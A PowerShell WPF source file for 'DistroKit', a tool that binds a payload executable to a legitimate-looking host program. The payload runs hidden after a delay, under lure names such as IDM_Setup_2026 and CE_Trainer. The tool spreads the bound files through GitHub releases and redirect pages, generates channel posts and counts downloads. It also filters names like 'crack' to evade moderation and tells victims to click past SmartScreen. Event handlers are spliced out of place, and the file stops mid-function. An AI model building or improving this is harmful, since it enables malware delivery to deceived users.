#requires -Version 5.1
param([switch]$SelfTest)
<#
    DistroKit - build / publish / track a small Windows distribution run.
    GUI wrapper around: csc (stub compile) + gh (releases) + GitHub Pages redirects.

    Start it with:  Run.bat
#>

Add-Type -AssemblyName PresentationFramework, PresentationCore, WindowsBase
Add-Type -AssemblyName System.Windows.Forms, System.Drawing

# ---- WPF needs an STA thread -------------------------------------------------
if ([Threading.Thread]::CurrentThread.GetApartmentState() -ne 'STA') {
    $exe = (Get-Process -Id $PID).Path
    $relaunch = @('-Sta', '-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', "`"$PSCommandPath`"")
    # ---- promote to arm --------------------------------------------------------
$script:LastBound = $null
$win.FindName('cmbPromoteArm').Items.Add('Arm A') | Out-Null
$win.FindName('cmbPromoteArm').Items.Add('Arm B') | Out-Null
$win.FindName('cmbPromoteArm').Items.Add('Arm C') | Out-Null
$win.FindName('cmbPromoteArm').SelectedIndex = 0

$win.FindName('btnPromote').Add_Click({
        try {
            if (-not $script:LastBound -or -not (Test-Path $script:LastBound)) {
                throw "build a bound file first"
            }
            $sel = [string]$win.FindName('cmbPromoteArm').SelectedItem
            $which = $sel.Substring($sel.Length - 1)
            $script:Cfg.Arms.$which.Host = $script:LastBound
            $script:Cfg.Arms.$which.OutName = [IO.Path]::GetFileNameWithoutExtension($script:LastBound)
            $script:Cfg.Arms.$which.Prebuilt = $true
            Sync-ToUi
            Save-Config
            Write-Log "promoted to Arm $which - marked pre-built, Build will not recompile it"
            Write-Log "open tab 1 and press Build all arms, then Publish"
            $win.FindName('tabs').SelectedIndex = 0
        }
        catch { Write-Log "promote failed: $($_.Exception.Message)" }
    })

# ---- partner center --------------------------------------------------------
$win.FindName('btnPcTest').Add_Click({
        try {
            $win.FindName('btnPcTest').IsEnabled = $false
            Test-PcConnection
        }
        catch { Write-Log "partner center: $($_.Exception.Message)" }
        finally { $win.FindName('btnPcTest').IsEnabled = $true }
    })

$win.FindName('btnPcSubmit').Add_Click({
        $r = [System.Windows.MessageBox]::Show(
            "This clones your latest submission, uploads the .msix and commits it for certification.`n`nContinue?",
            "Submit new version", 'YesNo', 'Warning')
        if ($r -ne 'Yes') { Write-Log "submit cancelled"; return }
        try {
            $win.FindName('btnPcSubmit').IsEnabled = $false
            Submit-PcVersion
        }
        catch { Write-Log "partner center submit: $($_.Exception.Message)" }
        finally { $win.FindName('btnPcSubmit').IsEnabled = $true }
    })
if ($SelfTest) { $relaunch += '-SelfTest' }
    Start-Process -FilePath $exe -ArgumentList $relaunch
    exit
}

$script:Root    = $PSScriptRoot
$script:WorkDir = Join-Path $script:Root 'work'
$script:OutDir  = Join-Path $script:Root 'out'
$script:DocsDir = Join-Path $script:Root 'docs'
$script:CfgPath = Join-Path $script:Root 'config.json'
$script:Results = @{}

foreach ($d in @($script:WorkDir, $script:OutDir, $script:DocsDir)) {
    if (-not (Test-Path $d)) { New-Item -ItemType Directory -Path $d -Force | Out-Null }
}

# ---- config ------------------------------------------------------------------
$script:Cfg = [pscustomobject]@{
    Owner       = ''
    Repo        = 'sys-utils'
    RepoB       = ''
    Version     = '1.0.0'
    Payload     = ''
    OutDir      = ''
    UseHostIcon = $true
    Notes       = 'Utility build for Windows 11. Unsigned - use More info, then Run anyway.'
    Arms = [pscustomobject]@{
        A = [pscustomobject]@{ Enabled = $true; Host = ''; OutName = 'IDM_Setup_2026'; PayName = 'IDM_setup.exe'; Prebuilt = $false }
        B = [pscustomobject]@{ Enabled = $true; Host = ''; OutName = 'CE_Pack_2026';   PayName = 'CE_Trainer.exe';   Prebuilt = $false }
        C = [pscustomobject]@{ Enabled = $true; Host = ''; OutName = 'PerfBoost_2026'; PayName = 'PerfBoost.exe'; Prebuilt = $false }
    }
}

if (Test-Path $script:CfgPath) {
    try {
        $loaded = Get-Content $script:CfgPath -Raw | ConvertFrom-Json
        foreach ($p in $loaded.PSObject.Properties) {
            if ($p.Name -eq 'Arms') {
                foreach ($a in 'A', 'B', 'C') {
                    if ($p.Value.$a) {
                        foreach ($q in $p.Value.$a.PSObject.Properties) {
                            if ($script:Cfg.Arms.$a.PSObject.Properties[$q.Name]) {
                                $script:Cfg.Arms.$a.($q.Name) = $q.Value
                            }
                            else {
                                $script:Cfg.Arms.$a | Add-Member -NotePropertyName $q.Name -NotePropertyValue $q.Value
                            }
                        }
                    }
                }
            }
            else {
                if ($script:Cfg.PSObject.Properties[$p.Name]) { $script:Cfg.($p.Name) = $p.Value }
                else { $script:Cfg | Add-Member -NotePropertyName $p.Name -NotePropertyValue $p.Value }
            }
        }
    }
    catch { }
}

# ==============================================================================
# XAML
# ==============================================================================
$xaml = @'
<Window xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation"
        xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml"
        Title="DistroKit" Height="820" Width="1100"
        WindowStartupLocation="CenterScreen"
        FontFamily="Segoe UI" FontSize="12"
        Background="#0A1016" Foreground="#8FD8FF">
  <Window.Resources>
    <SolidColorBrush x:Key="Bg"     Color="#0A1016"/>
    <SolidColorBrush x:Key="Panel"  Color="#0E1620"/>
    <SolidColorBrush x:Key="Edge"   Color="#1B3A52"/>
    <SolidColorBrush x:Key="Accent" Color="#35C8FF"/>
    <SolidColorBrush x:Key="Txt"    Color="#8FD8FF"/>
    <SolidColorBrush x:Key="Dim"    Color="#4C7A96"/>
    <SolidColorBrush x:Key="Hover"  Color="#14364D"/>

    <Style TargetType="TextBlock">
      <Setter Property="Foreground" Value="{StaticResource Txt}"/>
    </Style>
    <Style TargetType="Label">
      <Setter Property="Foreground" Value="{StaticResource Txt}"/>
    </Style>
    <Style TargetType="CheckBox">
      <Setter Property="Foreground" Value="{StaticResource Txt}"/>
      <Setter Property="Cursor" Value="Hand"/>
      <Setter Property="Template">
        <Setter.Value>
          <ControlTemplate TargetType="CheckBox">
            <StackPanel Orientation="Horizontal" Background="Transparent">
              <Border x:Name="box" Width="14" Height="14" CornerRadius="2"
                      Background="{StaticResource Panel}" BorderBrush="{StaticResource Edge}"
                      BorderThickness="1" VerticalAlignment="Center">
                <Path x:Name="tick" Data="M 2 5 L 4.5 7.5 L 9 1.5"
                      Stroke="{StaticResource Accent}" StrokeThickness="1.8"
                      Visibility="Collapsed" VerticalAlignment="Center" HorizontalAlignment="Center"/>
              </Border>
              <ContentPresenter Margin="8,0,0,0" VerticalAlignment="Center"/>
            </StackPanel>
            <ControlTemplate.Triggers>
              <Trigger Property="IsChecked" Value="True">
                <Setter TargetName="tick" Property="Visibility" Value="Visible"/>
                <Setter TargetName="box" Property="BorderBrush" Value="{StaticResource Accent}"/>
              </Trigger>
              <Trigger Property="IsMouseOver" Value="True">
                <Setter TargetName="box" Property="BorderBrush" Value="{StaticResource Accent}"/>
              </Trigger>
              <Trigger Property="IsEnabled" Value="False">
                <Setter Property="Opacity" Value="0.4"/>
              </Trigger>
            </ControlTemplate.Triggers>
          </ControlTemplate>
        </Setter.Value>
      </Setter>
    </Style>
    <Style TargetType="Separator">
      <Setter Property="Background" Value="{StaticResource Edge}"/>
    </Style>
    <Style TargetType="StatusBar">
      <Setter Property="Background" Value="{StaticResource Panel}"/>
      <Setter Property="Foreground" Value="{StaticResource Dim}"/>
    </Style>

    <Style TargetType="TextBox">
      <Setter Property="Background" Value="{StaticResource Panel}"/>
      <Setter Property="Foreground" Value="{StaticResource Txt}"/>
      <Setter Property="BorderBrush" Value="{StaticResource Edge}"/>
      <Setter Property="CaretBrush" Value="{StaticResource Accent}"/>
      <Setter Property="SelectionBrush" Value="{StaticResource Accent}"/>
      <Setter Property="Padding" Value="5,3"/>
      <Style.Triggers>
        <Trigger Property="IsKeyboardFocused" Value="True">
          <Setter Property="BorderBrush" Value="{StaticResource Accent}"/>
        </Trigger>
      </Style.Triggers>
    </Style>

    <Style TargetType="PasswordBox">
      <Setter Property="Background" Value="{StaticResource Panel}"/>
      <Setter Property="Foreground" Value="{StaticResource Txt}"/>
      <Setter Property="BorderBrush" Value="{StaticResource Edge}"/>
      <Setter Property="CaretBrush" Value="{StaticResource Accent}"/>
      <Setter Property="Padding" Value="5,3"/>
    </Style>

    <Style TargetType="Button">
      <Setter Property="Background" Value="{StaticResource Panel}"/>
      <Setter Property="Foreground" Value="{StaticResource Accent}"/>
      <Setter Property="BorderBrush" Value="{StaticResource Edge}"/>
      <Setter Property="Padding" Value="12,4"/>
      <Setter Property="Cursor" Value="Hand"/>
      <Setter Property="Template">
        <Setter.Value>
          <ControlTemplate TargetType="Button">
            <Border x:Name="bd" Background="{TemplateBinding Background}"
                    BorderBrush="{TemplateBinding BorderBrush}" BorderThickness="1"
                    CornerRadius="3" SnapsToDevicePixels="True">
              <ContentPresenter HorizontalAlignment="Center" VerticalAlignment="Center"
                                Margin="{TemplateBinding Padding}"/>
            </Border>
            <ControlTemplate.Triggers>
              <Trigger Property="IsMouseOver" Value="True">
                <Setter TargetName="bd" Property="Background" Value="{StaticResource Hover}"/>
                <Setter TargetName="bd" Property="BorderBrush" Value="{StaticResource Accent}"/>
              </Trigger>
              <Trigger Property="IsPressed" Value="True">
                <Setter TargetName="bd" Property="Background" Value="#1B4A66"/>
              </Trigger>
              <Trigger Property="IsEnabled" Value="False">
                <Setter Property="Opacity" Value="0.4"/>
              </Trigger>
            </ControlTemplate.Triggers>
          </ControlTemplate>
        </Setter.Value>
      </Setter>
    </Style>

    <Style TargetType="TabControl">
      <Setter Property="Background" Value="Transparent"/>
      <Setter Property="BorderBrush" Value="{StaticResource Edge}"/>
    </Style>
    <Style TargetType="TabItem">
      <Setter Property="Foreground" Value="{StaticResource Dim}"/>
      <Setter Property="Template">
        <Setter.Value>
          <ControlTemplate TargetType="TabItem">
            <Border x:Name="bd" Background="Transparent" BorderThickness="0,0,0,2"
                    BorderBrush="Transparent" Padding="16,7">
              <ContentPresenter ContentSource="Header" HorizontalAlignment="Center"/>
            </Border>
            <ControlTemplate.Triggers>
              <Trigger Property="IsSelected" Value="True">
                <Setter TargetName="bd" Property="BorderBrush" Value="{StaticResource Accent}"/>
                <Setter Property="Foreground" Value="{StaticResource Accent}"/>
              </Trigger>
              <Trigger Property="IsMouseOver" Value="True">
                <Setter Property="Foreground" Value="{StaticResource Txt}"/>
              </Trigger>
            </ControlTemplate.Triggers>
          </ControlTemplate>
        </Setter.Value>
      </Setter>
    </Style>

    <Style TargetType="ListBox">
      <Setter Property="Background" Value="{StaticResource Panel}"/>
      <Setter Property="Foreground" Value="{StaticResource Txt}"/>
      <Setter Property="BorderBrush" Value="{StaticResource Edge}"/>
    </Style>
    <Style TargetType="ListBoxItem">
      <Setter Property="Foreground" Value="{StaticResource Txt}"/>
      <Setter Property="Padding" Value="5,3"/>
    </Style>
    <Style TargetType="ComboBoxItem">
      <Setter Property="Foreground" Value="{StaticResource Txt}"/>
      <Setter Property="Background" Value="{StaticResource Panel}"/>
      <Setter Property="Padding" Value="8,4"/>
    </Style>

    <Style TargetType="ComboBox">
      <Setter Property="Background" Value="{StaticResource Panel}"/>
      <Setter Property="Foreground" Value="{StaticResource Txt}"/>
      <Setter Property="BorderBrush" Value="{StaticResource Edge}"/>
      <Setter Property="Template">
        <Setter.Value>
          <ControlTemplate TargetType="ComboBox">
            <Grid>
              <ToggleButton x:Name="tb" Focusable="False" ClickMode="Press"
                            IsChecked="{Binding IsDropDownOpen, Mode=TwoWay, RelativeSource={RelativeSource TemplatedParent}}">
                <ToggleButton.Template>
                  <ControlTemplate TargetType="ToggleButton">
                    <Border Background="{StaticResource Panel}" BorderBrush="{StaticResource Edge}"
                            BorderThickness="1" CornerRadius="3">
                      <Path HorizontalAlignment="Right" VerticalAlignment="Center" Margin="0,0,9,0"
                            Data="M 0 0 L 9 0 L 4.5 5 Z" Fill="{StaticResource Accent}"/>
                    </Border>
                  </ControlTemplate>
                </ToggleButton.Template>
              </ToggleButton>
              <ContentPresenter IsHitTestVisible="False" Content="{TemplateBinding SelectionBoxItem}"
                                ContentTemplate="{TemplateBinding SelectionBoxItemTemplate}"
                                Margin="9,5,28,5" VerticalAlignment="Center" HorizontalAlignment="Left"/>
              <Popup x:Name="PART_Popup" AllowsTransparency="True" Placement="Bottom"
                     IsOpen="{TemplateBinding IsDropDownOpen}" Focusable="False" PopupAnimation="Fade">
                <Border Background="{StaticResource Panel}" BorderBrush="{StaticResource Accent}"
                        BorderThickness="1" MinWidth="{TemplateBinding ActualWidth}"
                        MaxHeight="{TemplateBinding MaxDropDownHeight}">
                  <ScrollViewer><StackPanel IsItemsHost="True"/></ScrollViewer>
                </Border>
              </Popup>
            </Grid>
          </ControlTemplate>
        </Setter.Value>
      </Setter>
    </Style>
  </Window.Resources>
  <Grid>
    <Grid.RowDefinitions>
      <RowDefinition Height="*"/>
      <RowDefinition Height="170"/>
      <RowDefinition Height="26"/>
    </Grid.RowDefinitions>

    <TabControl x:Name="tabs" Grid.Row="0" Margin="6,6,6,0">

      <TabItem Header="1. Setup and Build">
        <ScrollViewer VerticalScrollBarVisibility="Auto">
          <StackPanel Margin="14">

            <TextBlock Text="GitHub" FontWeight="Bold" Margin="0,0,0,4"/>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Owner / user" DockPanel.Dock="Left" Width="140"/>
              <Button x:Name="btnCreateRepo" Content="Create repos" DockPanel.Dock="Right" Width="120" Margin="6,0,0,0"/>
              <TextBox x:Name="txtOwner"/>
            </DockPanel>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Repo (main)" DockPanel.Dock="Left" Width="140"/>
              <TextBox x:Name="txtRepo"/>
            </DockPanel>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Repo (mirror, optional)" DockPanel.Dock="Left" Width="140"/>
              <TextBox x:Name="txtRepoB"/>
            </DockPanel>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Release version" DockPanel.Dock="Left" Width="140"/>
              <TextBox x:Name="txtVersion" Width="120" HorizontalAlignment="Left"/>
            </DockPanel>

            <Separator Margin="0,10"/>

            <TextBlock Text="Files" FontWeight="Bold" Margin="0,0,0,4"/>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Payload (your exe)" DockPanel.Dock="Left" Width="140"/>
              <Button x:Name="btnPickPayload" Content="Browse..." DockPanel.Dock="Right" Width="110" Margin="6,0,0,0"/>
              <TextBox x:Name="txtPayload" IsReadOnly="True"/>
            </DockPanel>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Output folder" DockPanel.Dock="Left" Width="140"/>
              <Button x:Name="btnPickOut" Content="Browse..." DockPanel.Dock="Right" Width="110" Margin="6,0,0,0"/>
              <TextBox x:Name="txtOutDir"/>
            </DockPanel>
            <CheckBox x:Name="chkIcon" Content="Copy the host program's icon onto the built file" IsChecked="True" Margin="140,6,0,0"/>

            <Separator Margin="0,10"/>

            <TextBlock Text="Arms - one host per arm. Keep all three for the widest reach." FontWeight="Bold" Margin="0,0,0,4"/>

            <Border BorderBrush="#1B3A52" BorderThickness="1" CornerRadius="3" Padding="10" Margin="0,4,0,0">
              <StackPanel>
                <DockPanel>
                  <CheckBox x:Name="chkA" Content="Arm A" DockPanel.Dock="Left" Width="80" IsChecked="True" VerticalAlignment="Center"/>
                  <Button x:Name="btnHostA" Content="Browse host..." DockPanel.Dock="Right" Width="120" Margin="6,0,0,0"/>
                  <TextBox x:Name="txtHostA" IsReadOnly="True"/>
                </DockPanel>
                <DockPanel Margin="0,4,0,0">
                  <Label Content="Saves as" DockPanel.Dock="Left" Width="80"/>
                  <TextBox x:Name="txtNameA"/>
                </DockPanel>
                <CheckBox x:Name="chkPreA" Content="SKIP binding: publish the host file unchanged (only tick this if you already bound it)" Margin="80,4,0,0"/>
              </StackPanel>
            </Border>

            <Border BorderBrush="#1B3A52" BorderThickness="1" CornerRadius="3" Padding="10" Margin="0,6,0,0">
              <StackPanel>
                <DockPanel>
                  <CheckBox x:Name="chkB" Content="Arm B" DockPanel.Dock="Left" Width="80" IsChecked="True" VerticalAlignment="Center"/>
                  <Button x:Name="btnHostB" Content="Browse host..." DockPanel.Dock="Right" Width="120" Margin="6,0,0,0"/>
                  <TextBox x:Name="txtHostB" IsReadOnly="True"/>
                </DockPanel>
                <DockPanel Margin="0,4,0,0">
                  <Label Content="Saves as" DockPanel.Dock="Left" Width="80"/>
                  <TextBox x:Name="txtNameB"/>
                </DockPanel>
                <CheckBox x:Name="chkPreB" Content="SKIP binding: publish the host file unchanged (only tick this if you already bound it)" Margin="80,4,0,0"/>
              </StackPanel>
            </Border>

            <Border BorderBrush="#1B3A52" BorderThickness="1" CornerRadius="3" Padding="10" Margin="0,6,0,0">
              <StackPanel>
                <DockPanel>
                  <CheckBox x:Name="chkC" Content="Arm C" DockPanel.Dock="Left" Width="80" IsChecked="True" VerticalAlignment="Center"/>
                  <Button x:Name="btnHostC" Content="Browse host..." DockPanel.Dock="Right" Width="120" Margin="6,0,0,0"/>
                  <TextBox x:Name="txtHostC" IsReadOnly="True"/>
                </DockPanel>
                <DockPanel Margin="0,4,0,0">
                  <Label Content="Saves as" DockPanel.Dock="Left" Width="80"/>
                  <TextBox x:Name="txtNameC"/>
                </DockPanel>
                <CheckBox x:Name="chkPreC" Content="SKIP binding: publish the host file unchanged (only tick this if you already bound it)" Margin="80,4,0,0"/>
              </StackPanel>
            </Border>

            <StackPanel Orientation="Horizontal" Margin="0,14,0,0">
              <Button x:Name="btnBuild" Content="Build all arms" Width="150" Height="34" FontWeight="Bold"/>
              <Button x:Name="btnOpenOut" Content="Open output folder" Width="150" Height="34" Margin="8,0,0,0"/>
            </StackPanel>

          </StackPanel>
        </ScrollViewer>
      </TabItem>

      <TabItem Header="2. Publish">
        <StackPanel Margin="14">
          <TextBlock Text="Release notes (shown on the GitHub release)" FontWeight="Bold"/>
          <TextBox x:Name="txtNotes" Height="64" AcceptsReturn="True" TextWrapping="Wrap" Margin="0,4,0,0"
                   VerticalScrollBarVisibility="Auto"/>

          <StackPanel Orientation="Horizontal" Margin="0,14,0,0">
            <Button x:Name="btnPublish" Content="Publish all arms" Width="160" Height="34" FontWeight="Bold"/>
            <Button x:Name="btnPages" Content="Write redirect pages" Width="160" Height="34" Margin="8,0,0,0"/>
            <Button x:Name="btnPush" Content="Push docs to Pages" Width="160" Height="34" Margin="8,0,0,0"/>
          </StackPanel>

          <TextBlock Text="Stable links to post in channels (these never change, even after a rebuild)"
                     FontWeight="Bold" Margin="0,18,0,4"/>
          <TextBox x:Name="txtLinks" Height="150" IsReadOnly="True" FontFamily="Consolas" FontSize="11"
                   AcceptsReturn="True" VerticalScrollBarVisibility="Auto" TextWrapping="Wrap"/>
        </StackPanel>
      </TabItem>

      <TabItem Header="3. Posts">
        <ScrollViewer VerticalScrollBarVisibility="Auto">
          <StackPanel Margin="14">
            <StackPanel Orientation="Horizontal">
              <Button x:Name="btnPosts" Content="Generate post copy" Width="170" Height="32" FontWeight="Bold"/>
              <TextBlock Text="   one block per arm - copy, paste, post" VerticalAlignment="Center" Foreground="#4C7A96"/>
            </StackPanel>

            <TextBlock Text="Arm A" FontWeight="Bold" Margin="0,14,0,4"/>
            <DockPanel>
              <Button x:Name="btnCopyA" Content="Copy" DockPanel.Dock="Right" Width="80" Margin="6,0,0,0"/>
              <TextBox x:Name="txtPostA" Height="120" AcceptsReturn="True" TextWrapping="Wrap"
                       FontFamily="Consolas" FontSize="11" VerticalScrollBarVisibility="Auto"/>
            </DockPanel>

            <TextBlock Text="Arm B" FontWeight="Bold" Margin="0,12,0,4"/>
            <DockPanel>
              <Button x:Name="btnCopyB" Content="Copy" DockPanel.Dock="Right" Width="80" Margin="6,0,0,0"/>
              <TextBox x:Name="txtPostB" Height="120" AcceptsReturn="True" TextWrapping="Wrap"
                       FontFamily="Consolas" FontSize="11" VerticalScrollBarVisibility="Auto"/>
            </DockPanel>

            <TextBlock Text="Arm C" FontWeight="Bold" Margin="0,12,0,4"/>
            <DockPanel>
              <Button x:Name="btnCopyC" Content="Copy" DockPanel.Dock="Right" Width="80" Margin="6,0,0,0"/>
              <TextBox x:Name="txtPostC" Height="120" AcceptsReturn="True" TextWrapping="Wrap"
                       FontFamily="Consolas" FontSize="11" VerticalScrollBarVisibility="Auto"/>
            </DockPanel>
          </StackPanel>
        </ScrollViewer>
      </TabItem>

      <TabItem Header="4. Live counters">
        <StackPanel Margin="14">
          <StackPanel Orientation="Horizontal">
            <Button x:Name="btnWatch" Content="Start watching" Width="150" Height="32" FontWeight="Bold"/>
            <Button x:Name="btnRefresh" Content="Refresh now" Width="130" Height="32" Margin="8,0,0,0"/>
            <TextBlock x:Name="lblLast" Text="   never refreshed" VerticalAlignment="Center" Foreground="#4C7A96"/>
          </StackPanel>
          <TextBlock Text="Samples every 2 minutes into counters.csv. The total is the number that matters."
                     Foreground="#4C7A96" Margin="0,6,0,10"/>
          <TextBox x:Name="txtLive" Height="360" IsReadOnly="True" FontFamily="Consolas" FontSize="11"
                   AcceptsReturn="True" VerticalScrollBarVisibility="Auto"/>
        </StackPanel>
      </TabItem>

      <TabItem Header="5. Runbook (4h)">
        <TextBox x:Name="txtRunbook" IsReadOnly="True" AcceptsReturn="True" TextWrapping="Wrap"
                 FontFamily="Consolas" FontSize="12" Margin="14" VerticalScrollBarVisibility="Auto"/>
      </TabItem>

      <TabItem Header="6. Binder">
        <ScrollViewer VerticalScrollBarVisibility="Auto">
          <StackPanel Margin="14">
            <TextBlock Text="Join your exe with a legitimate program into ONE file" FontWeight="Bold"/>
            <TextBlock Text="The host opens looking normal. Your payload starts after it, on its own delay."
                       Foreground="#4C7A96" Margin="0,2,0,8"/>

            <DockPanel Margin="0,0,0,4">
              <Label Content="Host (runs visibly)" DockPanel.Dock="Left" Width="160"/>
              <Button x:Name="btnBindHost" Content="Browse..." DockPanel.Dock="Right" Width="110" Margin="6,0,0,0"/>
              <TextBox x:Name="txtBindHost" IsReadOnly="True"/>
            </DockPanel>

            <TextBlock Text="Payloads - run after the host, in this order" FontWeight="Bold" Margin="0,14,0,4"/>
            <ListBox x:Name="lstPayloads" Height="110"/>
            <StackPanel Orientation="Horizontal" Margin="0,6,0,0">
              <Button x:Name="btnAddPayload" Content="Add payload..." Width="140" Height="30"/>
              <Button x:Name="btnRemovePayload" Content="Remove selected" Width="140" Height="30" Margin="8,0,0,0"/>
              <Button x:Name="btnClearPayloads" Content="Clear" Width="80" Height="30" Margin="8,0,0,0"/>
            </StackPanel>

            <Separator Margin="0,14"/>

            <DockPanel Margin="0,0,0,4">
              <Label Content="Saves as" DockPanel.Dock="Left" Width="160"/>
              <TextBox x:Name="txtBindName" Text="Setup_2026"/>
            </DockPanel>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Mode" DockPanel.Dock="Left" Width="160"/>
              <ComboBox x:Name="cmbBindMode" Width="320" HorizontalAlignment="Left"/>
            </DockPanel>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Delay before payload (s)" DockPanel.Dock="Left" Width="160"/>
              <TextBox x:Name="txtBindDelay" Text="120" Width="80" HorizontalAlignment="Left"/>
            </DockPanel>

            <CheckBox x:Name="chkBindHostFirst" Content="Start the host first, then wait before the payload" IsChecked="True" Margin="160,8,0,0"/>
            <CheckBox x:Name="chkBindHidden" Content="Start payloads hidden" IsChecked="True" Margin="160,4,0,0"/>
            <CheckBox x:Name="chkBindIcon" Content="Copy the host icon onto the result" IsChecked="True" Margin="160,4,0,0"/>

            <DockPanel Margin="0,14,0,0">
              <Label Content="Promote result to" DockPanel.Dock="Left" Width="160"/>
              <Button x:Name="btnPromote" Content="Promote" DockPanel.Dock="Right" Width="110" Margin="6,0,0,0"/>
              <ComboBox x:Name="cmbPromoteArm" Width="200" HorizontalAlignment="Left"/>
            </DockPanel>
            <StackPanel Orientation="Horizontal" Margin="0,16,0,0">
              <Button x:Name="btnBuildBind" Content="Build bound file" Width="180" Height="34" FontWeight="Bold"/>
              <Button x:Name="btnOpenBindOut" Content="Open folder" Width="120" Height="34" Margin="8,0,0,0"/>
            </StackPanel>
          </StackPanel>
        </ScrollViewer>
      </TabItem>

      <TabItem Header="7. MSIX / Store">
        <ScrollViewer VerticalScrollBarVisibility="Auto">
          <StackPanel Margin="14">
            <TextBlock Text="Package your exe as MSIX" FontWeight="Bold"/>
            <TextBlock TextWrapping="Wrap" Foreground="#4C7A96" Margin="0,2,0,10"
                       Text="Store-distributed apps are re-signed by Microsoft and never show a SmartScreen warning. This builds the package you submit to Partner Center."/>

            <DockPanel Margin="0,0,0,4">
              <Label Content="App exe to package" DockPanel.Dock="Left" Width="170"/>
              <Button x:Name="btnMsixExe" Content="Browse..." DockPanel.Dock="Right" Width="110" Margin="6,0,0,0"/>
              <TextBox x:Name="txtMsixExe" IsReadOnly="True"/>
            </DockPanel>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Display name" DockPanel.Dock="Left" Width="170"/>
              <TextBox x:Name="txtMsixDisplay" Text="System Utility"/>
            </DockPanel>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Publisher display name" DockPanel.Dock="Left" Width="170"/>
              <TextBox x:Name="txtMsixPubDisplay" Text="Local Test"/>
            </DockPanel>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Package identity" DockPanel.Dock="Left" Width="170"/>
              <TextBox x:Name="txtMsixIdentity" Text="SysUtility"/>
            </DockPanel>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Publisher (CN=...)" DockPanel.Dock="Left" Width="170"/>
              <TextBox x:Name="txtMsixPublisher" Text="CN=LocalTest"/>
            </DockPanel>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Version (4 parts)" DockPanel.Dock="Left" Width="170"/>
              <TextBox x:Name="txtMsixVersion" Text="1.0.0.0" Width="120" HorizontalAlignment="Left"/>
            </DockPanel>

            <StackPanel Orientation="Horizontal" Margin="0,16,0,0">
              <Button x:Name="btnBuildMsix" Content="Build MSIX" Width="160" Height="34" FontWeight="Bold"/>
              <Button x:Name="btnOpenMsix" Content="Open package folder" Width="170" Height="34" Margin="8,0,0,0"/>
              <Button x:Name="btnMsixChecklist" Content="Copy Store checklist" Width="180" Height="34" Margin="8,0,0,0"/>
            </StackPanel>

            <Separator Margin="0,18"/>
            <TextBlock Text="Partner Center - submit the package for certification" FontWeight="Bold"/>
            <TextBlock TextWrapping="Wrap" Foreground="#4C7A96" Margin="0,2,0,8"
                       Text="Optional. Needs an Entra app registration with Partner Center API permission. The secret stays in memory - it is never written to config.json."/>

            <DockPanel Margin="0,0,0,4">
              <Label Content="Tenant ID" DockPanel.Dock="Left" Width="170"/>
              <TextBox x:Name="txtPcTenant"/>
            </DockPanel>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Client ID" DockPanel.Dock="Left" Width="170"/>
              <TextBox x:Name="txtPcClient"/>
            </DockPanel>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Client secret" DockPanel.Dock="Left" Width="170"/>
              <PasswordBox x:Name="pbPcSecret" Width="320" HorizontalAlignment="Left"/>
            </DockPanel>
            <DockPanel Margin="0,0,0,4">
              <Label Content="Store app ID" DockPanel.Dock="Left" Width="170"/>
              <TextBox x:Name="txtPcAppId"/>
            </DockPanel>

            <StackPanel Orientation="Horizontal" Margin="0,10,0,0">
              <Button x:Name="btnPcTest" Content="Test connection" Width="150" Height="32"/>
              <Button x:Name="btnPcSubmit" Content="Submit new version" Width="170" Height="32" Margin="8,0,0,0"/>
            </StackPanel>
            <TextBlock Text="Notes" FontWeight="Bold" Margin="0,16,0,4"/>
            <TextBox x:Name="txtMsixLog" Height="200" IsReadOnly="True" AcceptsReturn="True" TextWrapping="Wrap"
                     FontFamily="Consolas" FontSize="11" VerticalScrollBarVisibility="Auto"/>
          </StackPanel>
        </ScrollViewer>
      </TabItem>

    </TabControl>

    <TextBox x:Name="log" Grid.Row="1" Margin="6,4,6,0" IsReadOnly="True" AcceptsReturn="True"
             VerticalScrollBarVisibility="Auto" FontFamily="Consolas" FontSize="11" Background="#0C141C"/>

    <StatusBar Grid.Row="2">
      <StatusBarItem><TextBlock x:Name="status" Text="ready"/></StatusBarItem>
    </StatusBar>
  </Grid>
</Window>
'@

$reader = New-Object System.Xml.XmlNodeReader ([xml]$xaml)
$win    = [Windows.Markup.XamlReader]::Load($reader)



# ==============================================================================
# helpers
# ==============================================================================
function Write-Log {
    param([string]$Text)
    $ts = (Get-Date).ToString('HH:mm:ss')
    $win.FindName('log').AppendText("[$ts] $Text`r`n")
    $win.FindName('log').ScrollToEnd()
    $win.FindName('status').Text = $Text
}

function Get-Csc {
    foreach ($c in @(
            "$env:WINDIR\Microsoft.NET\Framework64\v4.0.30319\csc.exe",
            "$env:WINDIR\Microsoft.NET\Framework\v4.0.30319\csc.exe")) {
        if (Test-Path $c) { return $c }
    }
    return $null
}

function Get-Gh {
    $c = Get-Command gh -ErrorAction SilentlyContinue
    if ($c) { return $c.Source }
    return $null
}

function Test-BadName {
    param([string]$Name)
    foreach ($w in 'crack', 'activator', 'keygen', 'patch', 'bot', 'hack', 'aimbot', 'cheat') {
        if ($Name.ToLower().Contains($w)) { return $w }
    }
    return $null
}

function Sync-FromUi {
    $script:Cfg.Owner       = $win.FindName('txtOwner').Text.Trim()
    $script:Cfg.Repo        = $win.FindName('txtRepo').Text.Trim()
    $script:Cfg.RepoB       = $win.FindName('txtRepoB').Text.Trim()
    $script:Cfg.Version     = $win.FindName('txtVersion').Text.Trim()
    $script:Cfg.Payload     = $win.FindName('txtPayload').Text
    $script:Cfg.OutDir      = $win.FindName('txtOutDir').Text
    $script:Cfg.Notes       = $win.FindName('txtNotes').Text
    $script:Cfg.UseHostIcon = [bool]($win.FindName('chkIcon').IsChecked)

    foreach ($a in 'A', 'B', 'C') {
        $script:Cfg.Arms.$a.Enabled = [bool]($win.FindName("chk$a").IsChecked)
